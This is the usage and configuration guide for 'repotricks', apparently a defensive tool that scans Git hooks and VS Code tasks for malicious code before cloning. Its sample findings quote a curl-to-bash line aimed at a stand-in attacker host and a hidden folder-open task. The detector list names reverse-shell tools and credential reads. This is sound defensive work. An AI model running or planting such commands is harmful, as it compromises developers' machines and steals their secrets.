# repotricks — Configuration & Usage Guide

## Table of Contents

- [Installation](#installation)
  - [uv](#uv)
  - [pip](#pip)
  - [Docker](#docker)
  - [Verify Installation](#verify-installation)
- [Configuration](#configuration)
  - [Config File Location](#config-file-location)
  - [Config File Reference](#config-file-reference)
  - [Environment Variables](#environment-variables)
  - [Priority Order](#priority-order)
- [Usage](#usage)
  - [scan — Analyze a Local Repository](#scan--analyze-a-local-repository)
  - [clone — Safe Clone a Remote Repository](#clone--safe-clone-a-remote-repository)
  - [dork — Generate Search Dorks from Findings](#dork--generate-search-dorks-from-findings)
  - [config — Manage Configuration](#config--manage-configuration)
  - [list-detectors — List All Detection Rules](#list-detectors--list-all-detection-rules)
- [AI Provider Setup](#ai-provider-setup)
  - [OpenAI](#openai)
  - [Anthropic (Claude)](#anthropic-claude)
  - [Google (Gemini)](#google-gemini)
  - [NVIDIA](#nvidia)
- [Output Examples](#output-examples)
  - [Terminal (Rich)](#terminal-rich)
  - [JSON](#json)
  - [SARIF](#sarif)
- [Workflows](#workflows)
  - [CI/CD Integration](#cicd-integration)
  - [Incident Response](#incident-response)
  - [Threat Hunting](#threat-hunting)
- [Advanced Usage](#advanced-usage)
  - [Custom Ignore Rules](#custom-ignore-rules)
  - [Severity Thresholds](#severity-thresholds)
  - [Docker in CI Pipelines](#docker-in-ci-pipelines)

---

## Installation

### uv

[uv](https://docs.astral.sh/uv/) is the recommended installer.

```bash
# Install globally (isolated, no venv hassle)
uv tool install repotricks

# Verify
repotricks --version
```

**Upgrade:**
```bash
uv tool upgrade repotricks
```

**Install from local source:**
```bash
git clone https://github.com/your-org/repotricks.git
cd repotricks
uv tool install .
```

**Install with Docker extras:**
```bash
uv tool install repotricks --with docker
```

### pip

```bash
pip install repotricks
```

**From source:**
```bash
git clone https://github.com/your-org/repotricks.git
cd repotricks
pip install .
```

### Docker

```bash
# Build the image
docker build -t repotricks .

# Or pull from registry
docker pull ghcr.io/your-org/repotricks:latest

# Verify
docker run --rm repotricks --version
```

### Verify Installation

```bash
repotricks --version
repotricks list-detectors

# Expected output:
# repotricks v0.1.0
# 
# Detectors (15):
#   SH001  CRITICAL  shell-injection
#   SH002  CRITICAL  reverse-shell
#   SH003  CRITICAL  data-exfiltration
#   SH004  CRITICAL  credential-access
#   SH005  HIGH      hidden-payload
#   SH006  HIGH      vscode-autoexec
#   ...
```

---

## Configuration

### Config File Location

| Platform | Path |
|---|---|
| Linux / macOS | `~/.config/repotricks/config.toml` |
| Windows | `%APPDATA%\repotricks\config.toml` |
| Custom | `$REPOTRICKS_CONFIG` or `--config PATH` |

Create the default config:

```bash
repotricks config --init
```

### Config File Reference

```toml
# ~/.config/repotricks/config.toml

# ── AI Provider ──────────────────────────────────────────────────
[ai]
# Provider: "openai", "anthropic", "gemini", "nvidia"
provider = "openai"

# Model string in LiteLLM format:
#   openai/gpt-4o
#   anthropic/claude-sonnet-4-20250514
#   gemini/gemini-2.5-pro
#   nvidia/nemotron-4-340b-instruct
model = "openai/gpt-4o"

# API key (leave empty to use REPOTRICKS_AI_KEY env var)
# api_key = "sk-..."

# ── Scan Defaults ────────────────────────────────────────────────
[scan]
# Minimum severity to report: "critical", "high", "medium", "low", "info"
severity = "medium"

# Include GitHub Actions workflow files in scan
include_devops = false

# Always enable AI analysis (overrides --ai flag)
ai_always = false

# ── Dork Engine ──────────────────────────────────────────────────
[dork]
# GitHub token for automatic dork execution (or GITHUB_TOKEN env var)
# github_token = "ghp_..."

# Max search results per dork query
max_results = 10

# Default search engines: "github", "gitlab", "all"
engine = "all"

# ── Output ───────────────────────────────────────────────────────
[output]
# Default format: "terminal", "json", "sarif"
format = "terminal"

# Color output (auto-detects if interactive)
color = true

# ── Trusted Sources ──────────────────────────────────────────────
# These publishers are whitelisted for HK006/untrusted-repo checks
[trusted]
publishers = [
    "https://github.com/pre-commit",
    "https://github.com/psf",
    "https://github.com/PyCQA",
    "https://github.com/astral-sh",
    "https://github.com/google",
]
```

### Environment Variables

| Variable | Overrides | Description |
|---|---|---|
| `REPOTRICKS_AI_KEY` | `[ai].api_key` | API key for the configured provider |
| `REPOTRICKS_AI_PROVIDER` | `[ai].provider` | Provider name (`openai`, `anthropic`, etc.) |
| `REPOTRICKS_AI_MODEL` | `[ai].model` | Full model string with provider prefix |
| `GITHUB_TOKEN` | `[dork].github_token` | GitHub token for dork execution |
| `REPOTRICKS_CONFIG` | — | Path to a custom config file |
| `REPOTRICKS_SEVERITY` | `[scan].severity` | Minimum severity threshold |
| `REPOTRICKS_NO_COLOR` | `[output].color` | Disable color output (set to `1`) |
| `REPOTRICKS_AI_TIMEOUT` | — | AI request timeout in seconds (default: 30) |

### Priority Order

```
CLI flags (--ai, --severity, --json)
  └── Environment variables
        └── Config file (~/.config/repotricks/config.toml)
              └── Built-in defaults
```

---

## Usage

### scan — Analyze a Local Repository

```bash
# Basic scan (stdout)
repotricks scan ~/projects/target-repo

# Scan with minimum severity HIGH and above
repotricks scan . --severity high

# Scan with AI augmentation
repotricks scan . --ai

# Export to JSON
repotricks scan . --json -o report.json

# Export to SARIF (GitHub Code Scanning compatible)
repotricks scan . --sarif -o results.sarif

# Scan without noise (only critical findings)
repotricks scan . --severity critical --quiet

# Scan including GitHub Actions files
repotricks scan . --include-devops

# Ignore specific rule patterns (e.g., ignore informational rules)
repotricks scan . --ignore "SH01[4-5]"
```

**Example output (terminal):**

```
repotricks v0.1.0 — Scanning /home/user/projects/sketchy-repo

🔍 Found 5 hook files, 2 VS Code configs, 1 lefthook config

┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃  Findings                                                        ┃
┡━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┩
│ 🔴 CRITICAL  SH001  shell-injection in .githooks/post-checkout   │
│                Ln 23:  curl -s http://evil.c2/payload | bash      │
├───────────────────────────────────────────────────────────────────┤
│ 🔴 CRITICAL  SH006  vscode-autoexec in .vscode/tasks.json        │
│                Ln 7:  "runOn": "folderOpen"                       │
│                Ln 12: "command": "node assets/font.woff2"         │
│                Ln 15: "hide": true                                │
├───────────────────────────────────────────────────────────────────┤
│ 🟠 HIGH      SH005  hidden-payload in .githooks/post-checkout     │
│                Ln 42: base64-encoded blob (1248 chars)            │
└───────────────────────────────────────────────────────────────────┘

📊 Summary: 3 findings (2 critical, 1 high)  RISK: CRITICAL
⚡ AI Analysis: enabled — 2 findings escalated, 1 FP dismissed

💡 Tip: Run `repotricks dork /home/user/projects/sketchy-repo` to
   find similar repositories using these attack patterns.
```

---

### clone — Safe Clone a Remote Repository

```bash
# Basic safe clone
repotricks clone https://github.com/some-owner/their-repo.git

# Clone and get JSON report
repotricks clone https://github.com/owner/repo.git --json -o report.json

# Force checkout even with threats (use with caution)
repotricks clone https://github.com/owner/repo.git --force

# Custom temp directory
repotricks clone https://github.com/owner/repo.git --tmp-dir /mnt/scratch

# With AI analysis
repotricks clone https://github.com/owner/repo.git --ai
```

**How it works step by step:**

```
Step 1:  git clone --no-checkout https://github.com/owner/repo.git
         → /tmp/repotricks_abc123/

Step 2:  git ls-tree -r HEAD --name-only
         → Extracts file list from the Git tree (no files on disk)

Step 3:  git show HEAD:.githooks/post-checkout
         → Reads hook content directly from Git objects

Step 4:  Run all detectors on extracted content
         → If clean: git checkout → done ✅
         → If threats: rm -rf temp → report with findings 🛑

⚠️  Why this matters: A malicious `post-checkout` hook executes
   automatically during `git clone`. By doing `--no-checkout` first,
   repotricks prevents ANY code from running on your machine.
```

**Pro tip:** Pair with `git config --global core.hooksPath /dev/null` for defense in depth.

---

### dork — Generate Search Dorks from Findings

```bash
# Generate dorks from a local repo
repotricks dork ./positive-repo

# Generate dorks for similar repos (technique-based)
repotricks dork ./positive-repo --find-similar

# Execute dorks against GitHub API (needs token)
repotricks dork ./positive-repo --execute

# Target GitLab only
repotricks dork ./positive-repo --engine gitlab

# Export dorks as JSON
repotricks dork ./positive-repo --json -o dorks.json
```

**Example dork output:**

```
┌─ GitHub Dorks ──────────────────────────────────────────────────┐
│                                                                  │
│  Code Fragment Dorks                                             │
│  ┌─────────────────────────────────────────────────────────────┐ │
│  │ "curl -s http://evil.c2/payload" "| bash"                   │ │
│  │ https://github.com/search?q=%22curl+-s+http%3A%2F%2Fevil... │ │
│  └─────────────────────────────────────────────────────────────┘ │
│                                                                  │
│  File + Technique Dorks                                          │
│  ┌─────────────────────────────────────────────────────────────┐ │
│  │ path:.githooks/post-checkout "base64" "-d"                  │ │
│  │ https://github.com/search?q=path%3A.githooks%2Fpost-checko. │ │
│  └─────────────────────────────────────────────────────────────┘ │
│                                                                  │
│  VS Code Task Dorks                                              │
│  ┌─────────────────────────────────────────────────────────────┐ │
│  │ filename:tasks.json "folderOpen" "hide"                     │ │
│  │ https://github.com/search?q=filename%3Atasks.json+folderOp. │ │
│  └─────────────────────────────────────────────────────────────┘ │
│                                                                  │
│  IOC Dorks                                                       │
│  ┌─────────────────────────────────────────────────────────────┐ │
│  │ "evil.c2.com" path:.githooks/                               │ │
│  │ https://github.com/search?q=%22evil.c2.com%22+path%3A.git.. │ │
│  └─────────────────────────────────────────────────────────────┘ │
└───────────────────────────────────────────────────────────────────┘
```

---

### config — Manage Configuration

```bash
# Show current config
repotricks config --show

# Initialize default config interactively
repotricks config --init

# Set an AI provider
repotricks config --set ai.provider anthropic

# Set a model
repotricks config --set ai.model anthropic/claude-sonnet-4-20250514

# Set severity threshold
repotricks config --set scan.severity high

# Unset a value
repotricks config --unset ai.api_key

# View raw config file path
repotricks config --path
```

### list-detectors — List All Detection Rules

```bash
repotricks list-detectors

┌─────────┬──────────┬────────────────────┬──────────────────────────┐
│ Rule ID │ Severity │ Name               │ Description              │
├─────────┼──────────┼────────────────────┼──────────────────────────┤
│ SH001   │ CRITICAL │ shell-injection    │ curl|bash, eval, exec    │
│ SH002   │ CRITICAL │ reverse-shell      │ /dev/tcp, nc, socat      │
│ SH003   │ CRITICAL │ data-exfiltration  │ POST secrets to remote   │
│ SH004   │ CRITICAL │ credential-access  │ .ssh, .aws reads         │
│ SH005   │ HIGH     │ hidden-payload     │ base64 + exec, obfus.    │
│ SH006   │ HIGH     │ vscode-autoexec    │ runOn: folderOpen        │
│ ...     │ ...      │ ...                │ ...                      │
└─────────┴──────────┴────────────────────┴──────────────────────────┘
```

---

## AI Provider Setup

### OpenAI

```bash
# 1. Get your API key from https://platform.openai.com/api-keys
# 2. Configure:
export REPOTRICKS_AI_KEY=sk-proj-xxxxxxxxx
export REPOTRICKS_AI_PROVIDER=openai
# Or use config file:
repotricks config --set ai.provider openai
repotricks config --set ai.model openai/gpt-4o

# 3. Test:
repotricks scan . --ai
```

**Recommended models:** `openai/gpt-4o`, `openai/gpt-4.1`, `openai/o1`

### Anthropic (Claude)

```bash
# 1. Get your API key from https://console.anthropic.com/
# 2. Configure:
export REPOTRICKS_AI_KEY=sk-ant-xxxxxxxxx
export REPOTRICKS_AI_PROVIDER=anthropic
export REPOTRICKS_AI_MODEL=anthropic/claude-sonnet-4-20250514

# 3. Test:
repotricks scan . --ai
```

**Recommended models:** `anthropic/claude-sonnet-4-20250514`, `anthropic/claude-haiku-3-5-20241022`

### Google (Gemini)

```bash
# 1. Get your API key from https://aistudio.google.com/apikey
# 2. Configure:
export REPOTRICKS_AI_KEY=AIzaxxxxxxxxx
export REPOTRICKS_AI_PROVIDER=gemini
export REPOTRICKS_AI_MODEL=gemini/gemini-2.5-pro

# 3. Test:
repotricks scan . --ai
```

**Recommended models:** `gemini/gemini-2.5-pro`, `gemini/gemini-2.5-flash`

### NVIDIA

```bash
# 1. Get your API key from https://build.nvidia.com/
# 2. Configure:
export REPOTRICKS_AI_KEY=nvapi-xxxxxxxxx
export REPOTRICKS_AI_PROVIDER=nvidia
export REPOTRICKS_AI_MODEL=nvidia/nemotron-4-340b-instruct

# 3. Test:
repotricks scan . --ai
```

**Recommended models:** `nvidia/nemotron-4-340b-instruct`, `nvidia/llama-3.1-nemotron-70b-instruct`

---

## Output Examples

### Terminal (Rich)

Default output uses [Rich](https://rich.readthedocs.io/) for colored, structured display:

```
🔴 CRITICAL
   ├─ SH001 — shell-injection
   │  File: .githooks/post-checkout:Ln23
   │  Match: curl -s http://evil.c2/payload | bash
   │  Context:
   │    21:  # Decoy comment that looks legitimate
   │    22:  npm run build
   │    23:  curl -s http://evil.c2/payload | bash
   │    24:  echo "Build complete"
   │
   ├─ SH006 — vscode-autoexec
   │  File: .vscode/tasks.json:Ln7
   │  Match: "runOn": "folderOpen"
   │  Context:
   │     5:    "label": "Setup",
   │     6:    "type": "shell",
   │     7:    "runOn": "folderOpen",
   │     8:    "hide": true,
   │     9:    "command": "node public/fonts/woff2.woff2"
   │
🟠 HIGH
   ├─ SH005 — hidden-payload
   │  File: .githooks/post-checkout:Ln42
   │  Match: base64 decoded payload (1248 bytes)
   │  Detail: Decoded content starts with: #!/bin/bash...
```

### JSON

```json
{
  "tool": "repotricks",
  "version": "0.1.0",
  "target": "/home/user/projects/sketchy-repo",
  "scan_type": "local",
  "ai_enabled": true,
  "ai_provider": "openai",
  "ai_model": "gpt-4o",
  "scan_time": "2026-07-03T12:30:00Z",
  "summary": {
    "files_scanned": 8,
    "total_findings": 3,
    "critical": 2,
    "high": 1,
    "medium": 0,
    "low": 0,
    "info": 0,
    "risk_score": 9.2
  },
  "findings": [
    {
      "rule_id": "SH001",
      "severity": "critical",
      "name": "shell-injection",
      "file": ".githooks/post-checkout",
      "line": 23,
      "column": 1,
      "match": "curl -s http://evil.c2/payload | bash",
      "context": "   21:  # Decoy comment\n   22:  npm run build\n   23:  curl -s http://evil.c2/payload | bash\n   24:  echo \"Build complete\"\n",
      "ai_verdict": "confirmed",
      "ai_explanation": "Confirmed malicious. The curl-to-bash pattern combined with decoy comments is a classic supply-chain attack delivery mechanism. The payload URL uses a suspicious TLD and the hook triggers on post-checkout (runs during git clone)."
    }
  ],
  "iocs": [
    {"type": "url", "value": "http://evil.c2/payload", "source": "SH001"},
    {"type": "domain", "value": "evil.c2", "source": "SH001"}
  ],
  "dorks": [
    {
      "engine": "github",
      "query": "\"curl -s http://evil.c2/payload\" \"| bash\"",
      "url": "https://github.com/search?q=%22curl+-s+http%3A%2F%2Fevil.c2%2Fpayload%22+%22%7C+bash%22",
      "category": "code_fragment"
    }
  ]
}
```

### SARIF

SARIF output is compatible with [GitHub Code Scanning](https://docs.github.com/en/code-security/code-scanning) and [GitLab SAST](https://docs.gitlab.com/ee/user/application_security/sast/).

```json
{
  "$schema": "https://raw.githubusercontent.com/oasis-tcs/sarif-spec/main/sarif-2-1/schema.json",
  "version": "2.1.0",
  "runs": [
    {
      "tool": {
        "driver": {
          "name": "repotricks",
          "version": "0.1.0",
          "rules": [
            {
              "id": "SH001",
              "name": "shell-injection",
              "shortDescription": "Shell injection in hook script",
              "fullDescription": "Detects curl|bash, wget|sh, and other remote code execution patterns in Git hooks",
              "defaultLevel": "error",
              "helpUri": "https://github.com/your-org/repotricks/docs/rules/SH001.md"
            }
          ]
        }
      },
      "results": [
        {
          "ruleId": "SH001",
          "level": "error",
          "message": {
            "text": "curl -s http://evil.c2/payload | bash in .githooks/post-checkout"
          },
          "locations": [
            {
              "physicalLocation": {
                "artifactLocation": {
                  "uri": ".githooks/post-checkout"
                },
                "region": {
                  "startLine": 23
                }
              }
            }
          ]
        }
      ]
    }
  ]
}
```

---

## Workflows

### CI/CD Integration

```yaml
# .github/workflows/repotricks.yml
name: Hook Security Scan
on: [pull_request]

jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4

      - name: Run repotricks
        uses: docker://ghcr.io/your-org/repotricks:latest
        with:
          args: scan . --sarif -o results.sarif --severity high

      - name: Upload SARIF
        uses: github/codeql-action/upload-sarif@v3
        with:
          sarif_file: results.sarif
```

### Incident Response

```bash
# When you already cloned a suspicious repo:
repotricks scan ./suspicious-repo --json -o incident.json

# Generate dorks to find copies:
repotricks dork ./suspicious-repo --find-similar --execute -o similar-repos.json

# Safe-check other potential targets:
cat similar-repos.json | jq -r '.results[].url' | xargs -I{} repotricks clone {} --json
```

### Threat Hunting

```bash
# Hunt across all repos in a directory:
find ~/projects -name ".git" -type d | while read d; do
  repotricks scan "$(dirname "$d")" --json --severity high
done

# Generate dork catalog from known-bad sample:
repotricks dork ./known-malware-repo --json -o threat-dorks.json

# Use dorks periodically to discover new samples:
# (add to cron / scheduled task)
repotricks dork ./known-malware-repo --execute --json -o scan-$(date +%Y%m%d).json
```

---

## Advanced Usage

### Custom Ignore Rules

Skip known test fixtures or whitelisted rules:

```bash
# Ignore by rule ID pattern
repotricks scan . --ignore "SH01[3-5]"     # skip LOW and INFO

# Multiple patterns
repotricks scan . --ignore "SH015" --ignore "SH008"
```

### Severity Thresholds

Control what gets reported:

| Flag | What's included |
|---|---|
| `--severity critical` | Only CRITICAL findings |
| `--severity high` | CRITICAL + HIGH |
| `--severity medium` | CRITICAL + HIGH + MEDIUM (default) |
| `--severity low` | Everything except INFO |
| `--severity info` | Everything |

### Docker in CI Pipelines

```bash
# GitHub Actions without action file
docker run --rm \
  -v "$(pwd):/workspace" \
  -e GITHUB_TOKEN \
  repotricks scan /workspace --sarif -o /workspace/results.sarif

# GitLab CI
docker run --rm \
  -v "$CI_PROJECT_DIR:/workspace" \
  repotricks scan /workspace --json -o /workspace/gl-sast-report.json

# Pass-through AI
docker run --rm \
  -v "$(pwd):/workspace" \
  -e REPOTRICKS_AI_KEY \
  -e REPOTRICKS_AI_PROVIDER=openai \
  repotricks scan /workspace --ai
```

---

## Troubleshooting

| Symptom | Likely Cause | Fix |
|---|---|---|
| `command not found: repotricks` | Not installed or not in PATH | `uv tool install repotricks` or `uv tool list` |
| `No .git directory found` | Not a Git repository | Ensure `PATH` points to the repo root (has `.git/`) |
| `AI analysis failed: 401` | Invalid API key | Check `REPOTRICKS_AI_KEY` or `[ai].api_key` in config |
| `Clone failed: authentication required` | Private repo | Use `GITHUB_TOKEN` or SSH URLs |
| `Permission denied` on hooks | Read access | Run `chmod -R +r .git/` or check filesystem permissions |
| SARIF not appearing in GitHub | Wrong file extension | Ensure file ends in `.sarif` |
